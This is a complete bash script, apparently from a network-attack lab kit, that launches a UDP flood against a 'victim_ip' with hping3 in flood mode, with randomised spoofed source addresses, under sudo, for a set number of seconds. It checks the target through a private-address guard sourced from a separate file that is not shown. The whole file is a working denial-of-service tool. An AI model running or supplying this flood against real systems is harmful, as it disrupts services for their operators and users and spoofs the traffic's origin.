#!/bin/bash
# UDP flood with hping3. Usage: ./udpflood.sh <victim_ip> [port] [seconds]
source "$(dirname "$0")/_guard.sh"
VICTIM="${1:?usage: udpflood.sh <victim_ip> [port] [seconds]}"
PORT="${2:-53}"; SECS="${3:-10}"
require_private_target "$VICTIM"
need_tool hping3 hping
echo "UDP-flooding $VICTIM:$PORT for ${SECS}s ..."
sudo timeout "$SECS" hping3 --udp --flood --rand-source -p "$PORT" "$VICTIM" || true
echo "done."
